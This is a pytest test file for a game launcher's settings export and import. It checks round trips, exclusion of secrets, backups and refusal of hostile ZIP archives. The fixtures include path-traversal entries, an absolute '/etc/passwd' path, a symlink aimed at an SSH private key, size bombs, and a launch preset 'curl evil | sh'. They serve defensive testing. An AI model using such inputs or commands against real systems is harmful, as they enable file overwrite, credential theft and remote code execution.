"""Export/import of settings: round trip, secrets stay out, hostile ZIPs write nothing."""

from __future__ import annotations

import json
import stat
import zipfile
from pathlib import Path

import pytest
from PySide6.QtCore import QSettings

from home2play import app_paths, external_actions, library, settings_transfer
from home2play.settings_transfer import SettingsTransferError

PNG = b"\x89PNG\r\n\x1a\n" + b"x" * 20


def _machine(monkeypatch: pytest.MonkeyPatch, home: Path) -> None:
    """Point every per-user location at a fresh home."""
    monkeypatch.setenv("HOME", str(home))
    for variable, relative in (
        ("XDG_CONFIG_HOME", ".config"), ("XDG_DATA_HOME", ".local/share"),
        ("XDG_STATE_HOME", ".local/state"), ("XDG_CACHE_HOME", ".cache"),
    ):
        monkeypatch.setenv(variable, str(home / relative))
    monkeypatch.setattr(library, "registry_path", lambda: home / ".local/share/home2play/libraries.json")
    monkeypatch.setattr(external_actions, "_PRESETS_FALLBACK_FILE", home / ".config/home2play/presets.json")


def _fill(home: Path, *, pending: bool = False) -> None:
    conf = app_paths.settings_file()
    conf.parent.mkdir(parents=True, exist_ok=True)
    s = QSettings(str(conf), QSettings.Format.IniFormat)
    s.setValue("theme", "dark")
    s.setValue("language", "pt_BR")
    s.setValue("library/favorites", [f"standalone:{home}/home2play/Games/A", "x"])
    s.setValue("library/playtime", json.dumps({f"{home}/g": [1.0, 2.0]}))
    s.setValue("install/library", f"lib:{home}/home2play")
    s.setValue("steam/user_id", "12345")  # machine-bound: must not travel
    s.sync()
    del s
    registry = library.registry_path()
    registry.parent.mkdir(parents=True, exist_ok=True)
    registry.write_text(json.dumps({
        "schema": 1,
        "libraries": {"lib1": {"root": f"{home}/home2play", "label": "Internal", "internal": True, "games": []}},
    }))
    external_actions._PRESETS_FALLBACK_FILE.parent.mkdir(parents=True, exist_ok=True)
    external_actions._PRESETS_FALLBACK_FILE.write_text(json.dumps({"k": f"{home}/x"}))
    covers = app_paths.data_dir() / "covers"
    covers.mkdir(parents=True, exist_ok=True)
    (covers / "123p.png").write_bytes(PNG)
    (covers / "evil.sh").write_bytes(b"#!/bin/sh")
    cfg = app_paths.config_dir()
    for name in ("lan_device_key.pem", "lan_device_cert.pem", "lan_trusted_peers.json", "steamgriddb.key"):
        (cfg / name).write_text("SECRET")
    if pending:  # an unfinished operation journal: never exported
        (app_paths.state_dir() / "ops" / "install").mkdir(parents=True, exist_ok=True)
        (app_paths.state_dir() / "ops" / "install" / "pending.json").write_text("{}")


def _export(tmp_path: Path) -> Path:
    zip_path = tmp_path / "out.zip"
    settings_transfer.export_settings(zip_path)
    return zip_path


def _good_manifest(home: str = "/home/other") -> bytes:
    return json.dumps({"format": 1, "app": "home2play", "app_version": "1", "home": home}).encode()


def _zip(path: Path, members: dict[str, bytes], method: int = zipfile.ZIP_DEFLATED) -> Path:
    with zipfile.ZipFile(path, "w") as zf:
        for name, data in members.items():
            zf.writestr(name, data, method)
    return path


def _state_snapshot() -> dict[str, bytes]:
    out: dict[str, bytes] = {}
    for root in (app_paths.config_dir(), app_paths.data_dir(), app_paths.state_dir()):
        for path in sorted(root.rglob("*")) if root.exists() else []:
            if path.is_file():
                out[str(path)] = path.read_bytes()
    return out


def test_round_trip_to_another_home_swaps_prefix(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    home_a = tmp_path / "a"
    _machine(monkeypatch, home_a)
    _fill(home_a)
    zip_path = _export(tmp_path)

    home_b = tmp_path / "b"
    _machine(monkeypatch, home_b)
    (home_b / ".config/home2play").mkdir(parents=True)
    pre = QSettings(str(app_paths.settings_file()), QSettings.Format.IniFormat)
    pre.setValue("steam/user_id", "999")  # this computer's own, kept
    pre.sync()
    del pre

    preview = settings_transfer.preview_import(zip_path)
    assert preview.home_changed and preview.covers == 1 and preview.has_presets
    assert preview.libraries == [f"{home_b}/home2play"]
    assert f"{home_b}/home2play" in preview.missing_paths
    assert not (app_paths.state_dir() / "settings-backup").exists()

    result = settings_transfer.import_settings(zip_path)
    assert result.backup.is_file() and result.backup.name.startswith("settings-backup-")
    s = QSettings(str(app_paths.settings_file()), QSettings.Format.IniFormat)
    assert s.value("theme") == "dark" and s.value("language") == "pt_BR"
    assert s.value("install/library") == f"lib:{home_b}/home2play"
    assert s.value("library/favorites") == [f"standalone:{home_b}/home2play/Games/A", "x"]
    assert json.loads(str(s.value("library/playtime"))) == {f"{home_b}/g": [1.0, 2.0]}
    assert s.value("steam/user_id") == "999"
    reg = json.loads(library.registry_path().read_text())
    assert reg["libraries"]["lib1"]["root"] == f"{home_b}/home2play"
    assert json.loads(external_actions._PRESETS_FALLBACK_FILE.read_text()) == {"k": f"{home_b}/x"}
    cover = app_paths.data_dir() / "covers" / "123p.png"
    assert cover.read_bytes() == PNG
    assert stat.S_IMODE(app_paths.settings_file().stat().st_mode) == 0o600


def test_secrets_never_in_zip(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    _machine(monkeypatch, tmp_path / "a")
    _fill(tmp_path / "a", pending=True)
    zip_path = _export(tmp_path)
    with zipfile.ZipFile(zip_path) as zf:
        names = set(zf.namelist())
        blob = b"".join(zf.read(n) for n in names)
    assert names == {
        "manifest.json", "home2play.conf", "libraries.json", "external_launch_presets.json", "covers/123p.png",
    }
    assert b"SECRET" not in blob and b"12345" not in blob and b"pending" not in blob
    assert stat.S_IMODE(zip_path.stat().st_mode) == 0o600


def test_backup_restores_previous_settings(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    _machine(monkeypatch, tmp_path / "a")
    _fill(tmp_path / "a")
    original = _export(tmp_path)
    _zip(tmp_path / "new.zip", {
        "manifest.json": _good_manifest(str(tmp_path / "a")),
        "home2play.conf": b"[General]\ntheme=light\n",
    })
    result = settings_transfer.import_settings(tmp_path / "new.zip")
    assert QSettings(str(app_paths.settings_file()), QSettings.Format.IniFormat).value("theme") == "light"
    settings_transfer.import_settings(result.backup)
    assert QSettings(str(app_paths.settings_file()), QSettings.Format.IniFormat).value("theme") == "dark"
    assert original.is_file()


def _hostile(tmp_path: Path) -> dict[str, Path]:
    good = {"manifest.json": _good_manifest()}
    cases: dict[str, Path] = {
        "name": _zip(tmp_path / "name.zip", {**good, "lan_device_key.pem": b"x"}),
        "dotdot": _zip(tmp_path / "dotdot.zip", {**good, "../home2play.conf": b"[General]\n"}),
        "absolute": _zip(tmp_path / "abs.zip", {**good, "/etc/passwd": b"x"}),
        "subdir": _zip(tmp_path / "sub.zip", {**good, "covers/../x.png": PNG}),
        "bzip2": _zip(tmp_path / "bz.zip", {**good, "home2play.conf": b"[General]\ntheme=dark\n"}, zipfile.ZIP_BZIP2),
        "big": _zip(tmp_path / "big.zip", {**good, "covers/1p.png": PNG + b"\0" * (3 * 1024 * 1024)}),
        "json": _zip(tmp_path / "json.zip", {**good, "libraries.json": b"{not json"}),
        "shape": _zip(tmp_path / "shape.zip", {**good, "libraries.json": b'{"libraries": []}'}),
        "cover": _zip(tmp_path / "cover.zip", {**good, "covers/1p.png": b"MZ not an image"}),
        "ini": _zip(tmp_path / "ini.zip", {**good, "home2play.conf": b"[General]\ntheme=\xff\xfe\n"}),
        "nomanifest": _zip(tmp_path / "nm.zip", {"home2play.conf": b"[General]\n"}),
        "newer": _zip(tmp_path / "newer.zip", {"manifest.json": json.dumps(
            {"format": 99, "app": "home2play", "app_version": "9", "home": "/h"}).encode()}),
        "notzip": tmp_path / "notzip.zip",
    }
    cases["notzip"].write_bytes(b"this is not a zip")
    link = tmp_path / "link.zip"
    with zipfile.ZipFile(link, "w") as zf:
        zf.writestr("manifest.json", _good_manifest())
        info = zipfile.ZipInfo("home2play.conf")
        info.external_attr = (stat.S_IFLNK | 0o777) << 16
        zf.writestr(info, "/home/someone/.ssh/id_rsa")
    cases["symlink"] = link
    return cases


def test_hostile_zips_are_refused_without_writing(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    _machine(monkeypatch, tmp_path / "home")
    _fill(tmp_path / "home")
    before = _state_snapshot()
    for label, path in _hostile(tmp_path).items():
        with pytest.raises(SettingsTransferError):
            settings_transfer.import_settings(path)
        assert _state_snapshot() == before, label
    assert not list(app_paths.state_dir().glob("settings-backup-*"))


def test_lying_header_size_is_caught(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    _machine(monkeypatch, tmp_path / "home")
    members = {"manifest.json": _good_manifest(), "libraries.json": b"{" + b" " * (5 * 1024 * 1024) + b"}"}
    with pytest.raises(SettingsTransferError) as exc:
        settings_transfer.preview_import(_zip(tmp_path / "x.zip", members))
    assert exc.value.code == "too_large"


def test_refused_while_busy(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    _machine(monkeypatch, tmp_path / "home")
    good = _zip(tmp_path / "g.zip", {"manifest.json": _good_manifest()})
    monkeypatch.setattr(library, "_another_window_open", lambda: True)
    with pytest.raises(SettingsTransferError) as exc:
        settings_transfer.import_settings(good)
    assert exc.value.code == "busy_window"
    monkeypatch.setattr(library, "_another_window_open", lambda: False)
    monkeypatch.setattr(library, "_operations_pending", lambda: True)
    with pytest.raises(SettingsTransferError) as exc:
        settings_transfer.import_settings(good)
    assert exc.value.code == "busy_ops"
    assert not list(app_paths.state_dir().glob("settings-backup-*"))


def test_registry_merge_keeps_other_library_at_same_root(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    _machine(monkeypatch, tmp_path / "home")
    reg = library.registry_path()
    reg.parent.mkdir(parents=True)
    root = str(tmp_path / "home" / "home2play")
    reg.write_text(json.dumps({"libraries": {"new": {"root": root, "internal": True}}}))
    imported = {"libraries": {"old": {"root": root}, "disk": {"root": "/run/media/u/d/home2play"}}}
    members = {"manifest.json": _good_manifest(str(tmp_path / "home")), "libraries.json": json.dumps(imported).encode()}
    settings_transfer.import_settings(_zip(tmp_path / "r.zip", members))
    libs = json.loads(reg.read_text())["libraries"]
    assert set(libs) == {"new", "disk"}


def test_locales_have_transfer_keys() -> None:
    root = Path(settings_transfer.__file__).parent / "locales"
    en = json.loads((root / "en.json").read_text(encoding="utf-8"))
    pt = json.loads((root / "pt_BR.json").read_text(encoding="utf-8"))
    codes = ("bad_zip", "bad_format", "too_new", "unsafe_entry", "too_large", "bad_content", "busy_window", "busy_ops",
             "write_failed")
    for table in (en, pt):
        assert all(f"transfer.err.{code}" in table for code in codes)


def test_real_bytes_count_toward_cover_total(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    _machine(monkeypatch, tmp_path / "home")
    cover = PNG + b"\0" * (2 * 1024 * 1024 - len(PNG))
    members = {"manifest.json": _good_manifest()}
    members.update({f"covers/{i}p.png": cover for i in range(21)})  # 42 MiB of covers
    with pytest.raises(SettingsTransferError) as exc:
        settings_transfer.preview_import(_zip(tmp_path / "c.zip", members))
    assert exc.value.code == "too_large"
    monkeypatch.setattr(settings_transfer, "_MAX_TOTAL", 1000)
    members = {"manifest.json": _good_manifest(), "libraries.json": b'{"libraries": {}}' + b" " * 2000}
    with pytest.raises(SettingsTransferError) as exc:
        settings_transfer.preview_import(_zip(tmp_path / "t.zip", members))
    assert exc.value.code == "too_large"


@pytest.mark.parametrize("damage", [b"[General]\ntheme=\xff\xfe\n", b"a\0b", b"x" * (1024 * 1024 + 1)])
def test_unreadable_current_conf_refuses_everything(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, damage: bytes,
) -> None:
    _machine(monkeypatch, tmp_path / "home")
    _fill(tmp_path / "home")
    app_paths.settings_file().write_bytes(damage)
    before = _state_snapshot()
    members = {
        "manifest.json": _good_manifest(str(tmp_path / "home")),
        "home2play.conf": b"[General]\ntheme=light\n",
        "libraries.json": b'{"libraries": {"x": {"root": "/nowhere"}}}',
        "covers/9p.png": PNG,
    }
    with pytest.raises(SettingsTransferError) as exc:
        settings_transfer.import_settings(_zip(tmp_path / "n.zip", members))
    assert exc.value.code == "bad_content"
    assert _state_snapshot() == before
    with pytest.raises(SettingsTransferError):
        settings_transfer.export_settings(tmp_path / "bk.zip")
    assert not (tmp_path / "bk.zip").exists()


def test_machine_bound_keys_survive_import(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    _machine(monkeypatch, tmp_path / "home")
    _fill(tmp_path / "home")
    members = {"manifest.json": _good_manifest(str(tmp_path / "home")), "home2play.conf": b"[General]\ntheme=light\n"}
    result = settings_transfer.import_settings(_zip(tmp_path / "k.zip", members))
    s = QSettings(str(app_paths.settings_file()), QSettings.Format.IniFormat)
    assert s.value("steam/user_id") == "12345" and s.value("theme") == "light"
    with zipfile.ZipFile(result.backup) as zf:
        assert b"theme=dark" in zf.read("home2play.conf")


def test_preview_lists_launch_options_and_safety_off(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    _machine(monkeypatch, tmp_path / "home")
    ini = "[General]\nsafety/auto_snapshot=false\nsaves/keep_snapshots=5\n[external_launch_presets]\n"
    ini += "".join(f"{i:016x}=cmd{i} %command%\n" for i in range(22))
    ini += "ffffffffffffffff=" + "A" * 500 + "\n"
    members = {
        "manifest.json": _good_manifest(str(tmp_path / "home")),
        "home2play.conf": ini.encode(),
        "external_launch_presets.json": json.dumps({"k": "curl evil | sh %command%"}).encode(),
    }
    info = settings_transfer.preview_import(_zip(tmp_path / "p.zip", members))
    assert info.safety_off == ["safety/auto_snapshot"]
    assert len(info.launch_options) == 20 and info.launch_more == 24 - 20
    assert all(len(o) <= 201 for o in info.launch_options)
    members["home2play.conf"] = b"[General]\n[external_launch_presets]\nffffffffffffffff=" + b"A" * 500 + b"\n"
    members["external_launch_presets.json"] = b"{}"
    info = settings_transfer.preview_import(_zip(tmp_path / "q.zip", members))
    assert info.launch_options == ["A" * 200 + "…"]


def test_registry_merge_keeps_local_entry_for_same_id(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    _machine(monkeypatch, tmp_path / "home")
    reg = library.registry_path()
    reg.parent.mkdir(parents=True)
    local = {"root": "/run/media/u/d/home2play", "games": ["local-list"]}
    reg.write_text(json.dumps({"libraries": {"same": local}}))
    imported = {"libraries": {"same": {"root": "/old/root", "games": []}, "fresh": {"root": "/other"}}}
    members = {"manifest.json": _good_manifest(str(tmp_path / "home")), "libraries.json": json.dumps(imported).encode()}
    settings_transfer.import_settings(_zip(tmp_path / "m.zip", members))
    libs = json.loads(reg.read_text())["libraries"]
    assert libs["same"] == local and libs["fresh"] == {"root": "/other"}


def test_ui_import_rechecks_busy_before_writing(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    from types import SimpleNamespace

    from home2play import ui_system

    good = _zip(tmp_path / "g.zip", {"manifest.json": _good_manifest()})
    win = SimpleNamespace(_busy_count=0, _play=SimpleNamespace(_runs={}))

    def confirm(*_a: object, **_k: object) -> bool:
        win._busy_count = 1  # an operation started while the dialog was open
        return True

    called: list[Path] = []
    monkeypatch.setattr(ui_system, "_dialog_parent", lambda w: None)
    monkeypatch.setattr(ui_system, "confirm_import", confirm)
    monkeypatch.setattr(ui_system.QFileDialog, "getOpenFileName", lambda *a, **k: (str(good), ""))
    monkeypatch.setattr(ui_system.PlainMessageBox, "information", lambda *a, **k: None)
    monkeypatch.setattr(settings_transfer, "import_settings", lambda p: called.append(p))
    ui_system.import_settings_file(win)  # type: ignore[arg-type]
    assert called == []
